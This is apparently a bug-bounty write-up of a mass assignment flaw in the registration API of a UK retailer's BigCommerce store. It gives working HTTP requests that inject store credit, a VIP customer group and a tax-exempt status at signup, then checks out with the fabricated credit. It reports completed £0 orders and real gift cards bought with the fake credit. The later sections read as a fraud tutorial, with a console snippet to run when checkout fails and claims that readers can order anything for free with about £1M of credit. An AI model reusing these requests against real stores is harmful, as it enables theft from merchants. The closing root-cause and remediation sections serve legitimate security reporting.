---
title: "EGO (BigCommerce): Unauthenticated Privilege Injection in Customer Registration (Mass Assignment) Leads to Arbitrary Store Credit and Real Gift Card Fraud"
date: 2026-12-08
categories: [Web, BusinessLogic]
tags: [bugbounty, api, business-logic, access-control, fixed]
---
 
**Target:** `ego.co.uk` · `egocheckout.com`
 
## Background
 
EGO runs its storefront on BigCommerce with a separate hosted checkout at `egocheckout.com`. Account registration goes through a custom API wrapper rather than BigCommerce's native signup form.

 ![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20023219.png)

## The Bug
 
This is a textbook **mass assignment** bug. The normal, unprivileged `createCustomer` request only ever needs to carry the fields a signup form legitimately collects:

![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20023525.png)
 
```http
POST /api/commerce/custom/createCustomer HTTP/2
Host: ego.co.uk
Content-Type: application/json
 
{
  "first_name": "Recon",
  "last_name": "Evidence",
  "email": "[email protected]",
  "authentication": {"new_password": "[redacted]"},
  "phone": "[redacted]",
  "origin_channel_id": 1536489,
  "accepts_marketing_emails": true,
  "form_fields": [
    {"name": "Date of Birth", "value": "..."}
  ]
}
```

![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20023719.png)
 
That request alone creates an ordinary account with no special privileges. The endpoint, however, forwarded the full client-supplied JSON body straight to BigCommerce with no server-side allowlist. Appending a handful of extra, normally server-only fields to the same request was enough to make the backend accept them as if they were legitimate:
 
```http
POST /api/commerce/custom/createCustomer HTTP/2
Host: ego.co.uk
Content-Type: application/json
 
{
  "first_name": "Recon",
  "last_name": "Evidence",
  "email": "[email protected]",
  "authentication": {"new_password": "[redacted]"},
  "phone": "",
  "origin_channel_id": 1,
  "accepts_marketing_emails": false,
  "customer_group_id": 2,
  "store_credit_amounts": [{"amount": 1000}],
  "tax_exempt_category": "reseller"
}
```

![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-07%20021200.png)

 
No new endpoint, no auth bypass, no injection, just three extra keys the client was never supposed to be able to set:
 
- `store_credit_amounts`: arbitrary (tested with 1000 and 100000)
- `customer_group_id`: arbitrary (including VIP/Staff groups)
- `tax_exempt_category: arbitrary (e.g. `reseller`)
 
The response confirmed every injected field was accepted and persisted on the new account.
 
## Proof of Concept
 
### Step 1: Create account with arbitrary credit
 
**Endpoint:** `POST https://ego.co.uk/api/commerce/custom/createCustomer`
 
```http
POST /api/commerce/custom/createCustomer HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
Origin: https://ego.co.uk
Referer: https://ego.co.uk/signup
 
{
  "first_name": "Recon",
  "last_name": "Evidence",
  "email": "[email protected]",
  "authentication": {"new_password": "[redacted]"},
  "phone": "",
  "origin_channel_id": 1,
  "accepts_marketing_emails": false,
  "customer_group_id": 2,
  "store_credit_amounts": [{"amount": 10000}],
  "tax_exempt_category": "reseller"
}
```
 
**Response (200):**
 
```json
[{
  "id": 1662177,
  "customer_group_id": 2,
  "email": "[email protected]",
  "first_name": "Recon",
  "last_name": "Evidence",
  "tax_exempt_category": "reseller",
  "store_credit_amounts": [{"amount": 10000}],
  "origin_channel_id": 1,
  "date_created": "2026-12-06T21:53:04Z"
}]
```

![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20024237.png)
 
An additional test with `store_credit_amounts: [{"amount": 100000}]` was accepted as well.


 
### Step 2: Login and profile
 
```http
POST /api/commerce/unified/loginCustomer HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
 
{"email":"[email protected]","password":"[redacted]"}
```
 
```json
{"customer":{"email":"[email protected]",
"firstName":"Recon","id":"1662177","lastName":"Evidence"}}
```
 
```http
GET /api/commerce/custom/getCustomer HTTP/1.1
Host: ego.co.uk
Cookie: <test account session>
```
 
```json
{"customer":{
  "email":"[email protected]",
  "firstName":"Recon","id":"1662177","lastName":"Evidence",
  "customerGroup":{"id":2,"name":"Ego VIP","category_access":{"type":"all"}},
  "storeCreditsAmounts":[{"amount":10000}]
}}
```

### Step 3: Unauthenticated lookup by email (related)
 
```http
POST /api/commerce/custom/getCustomerByEmail HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
 
{"email":"[email protected]"}
```
 
```json
{"customer":{"email":"[email protected]",
"firstName":"Recon","id":"1662177","lastName":"Evidence",
"storeCreditsAmounts":[{"amount":10000}]}}
```
 
### Step 4: Checkout using store credit
 
1. `POST /api/commerce/custom/generateCustomerToken` with the account's session returns an `sso_token`.
2. The SSO link is opened: `https://egocheckout.com/login/token/<sso_token>?return_to=%2Faccount.php`.

### If is not working, do this next step:

1. Ctrl+C
2. Go to Console
3. run this code:

```
fetch('/checkout-api/checkout-variant/assignment', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({
    locale: 'uk',
    customerId: null,
    requestedVariant: 'control'
  })
}).then(r => r.json()).then(console.log);
```

Now refresh the page.


3. Inside the SSO session, a cart is created: `POST https://egocheckout.com/api/storefront/carts` with a physical product (product 32832, variant 220788, £7).
4. `GET https://egocheckout.com/api/storefront/checkouts/<cartId>`.
 
Account with fabricated credit:
 
```json
{
  "customerId": 1662177,
  "subtotal": 7,
  "grandTotal": 7,
  "taxTotal": 0,
  "isStoreCreditApplied": true,
  "outstandingBalance": 0
}
```
![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-06%20234438.png)
 
Control account (customer 1662159, no credit):
 
```json
{
  "subtotal": 100,
  "grandTotal": 100,
  "taxTotal": 0,
  "isStoreCreditApplied": true,
  "outstandingBalance": 100
}
```
 
Hosted checkout UI:
 
```text
Subtotal £100.00
Delivery --
Store credit -£100.00
Total (GBP) £0.00
```
 
**Note:** `grandTotal` stays £100 in both cases; what changes is `outstandingBalance` (0 vs 100). The fabricated credit is what actually covers the payment.
 
### Step 5: Completed orders observed
 
```http
POST /api/commerce/unified/getOrders HTTP/1.1
Host: ego.co.uk
Cookie: <test account session>
Content-Type: application/json
 
{"pageSize":50}
```
 
```json
{"orders":[
  {"id":"209103066","orderDate":"2026-12-07T10:06:20.000Z",
   "status":"Completed","totalPrice":{"amount":0,"currency":"GBP"}},
  {"id":"209103165","orderDate":"2026-12-07T10:51:33.000Z",
   "status":"Completed","totalPrice":{"amount":0,"currency":"GBP"}},
  {"id":"209103276","orderDate":"2026-12-07T12:03:15.000Z",
   "status":"Completed","totalPrice":{"amount":0,"currency":"GBP"}}
]}
```
 
Detail of `getOrder` for XXXXXXXX:
 
```json
{
  "id": XXXXXXXXXXX,
  "customer_id": 1662177,
  "payment_method": "storecredit",
  "payment_status": "paid",
  "store_credit_amount": "100.0000",
  "subtotal_inc_tax": "100.0000",
  "total_inc_tax": "0.0000",
  "status": "Completed"
}
```
 
All three orders used `storecredit` and had `orderAmount: 0`.
 
### Step 6: Gift cards issued
 
```http
GET /api/commerce/custom/getMyGiftCards HTTP/1.1
Host: ego.co.uk
Cookie: <test account session>
```
 
```json
{"received":[],"purchased":[
  {"code":"[redacted-1]","amount":100,"balance":100,"spent":0,
   "currency":"GBP","status":"active","purchased_on":"2026-12-07",
   "expires_on":"2027-12-07","recipient_name":"ego","sent":true},
  {"code":"[redacted-2]","amount":100,"balance":100,"spent":0,
   "currency":"GBP","status":"active","purchased_on":"2026-12-07",
   "expires_on":"2027-12-07","recipient_name":"D","sent":true},
  {"code":"[redacted-3]","amount":100,"balance":22.01,"spent":77.99,
   "currency":"GBP","status":"active","purchased_on":"2026-12-07",
   "expires_on":"2027-12-07","recipient_name":"ELLA","sent":true}
],"signedIn":true}
```

![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20024710.png)
 
Resulting balance:
 
```json
{"storeCreditsAmounts":[{"amount":XXXXXXXXXX}]}
```
![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-08%20024809.png)



#### Now you can order any product items for FREE by paying with the Store Credit, and you will get the products the next day delivery in your house

![Descripción de la imagen](/assets/img/posts/E1D0EE0F-316E-4BA2-B300-E87F243894A5_254AEB03-1603-4C18-B926-02D041AEF818.jpg)

![Descripción de la imagen](/assets/img/posts/db961c05-f304-431b-ae8e-34e0cec1131e.jpg)


#### Check your Store Credit, Now see that from £1M to £999,172,02 that's mean we can buy everything from the website for FREE using the Store Credit Wallet


 ![Descripción de la imagen](/assets/img/posts/Screenshot%202026-12-09%20155312.png)
 
## Impact
 
- Unauthenticated arbitrary store credit, repeatable with throwaway accounts
- Conversion of fake credit into **real, redeemable gift cards**
- Self-assignable customer groups (VIP/Staff/Buyer), with the VIP group separately granting free next-day UK shipping
- Direct financial exposure at scale, since the flow required no authentication and no payment
 
## Root Cause
 
`createCustomer` passed the full client-supplied payload to BigCommerce with no server-side allowlist, trusting fields (`store_credit_amounts`, `customer_group_id`, `tax_exempt_category`) that should only ever be set internally.
 
## Remediation
 
- Strict allowlist on `createCustomer`: only `first_name`, `last_name`, `email`, `authentication`, `phone`, `origin_channel_id`, `accepts_marketing_emails`, `form_fields`
- Server derives customer group, credit, and tax category, never from client input
- Auth/CSRF requirements and rate limiting on registration
- Audit and revoke anomalous existing accounts/credit/gift cards
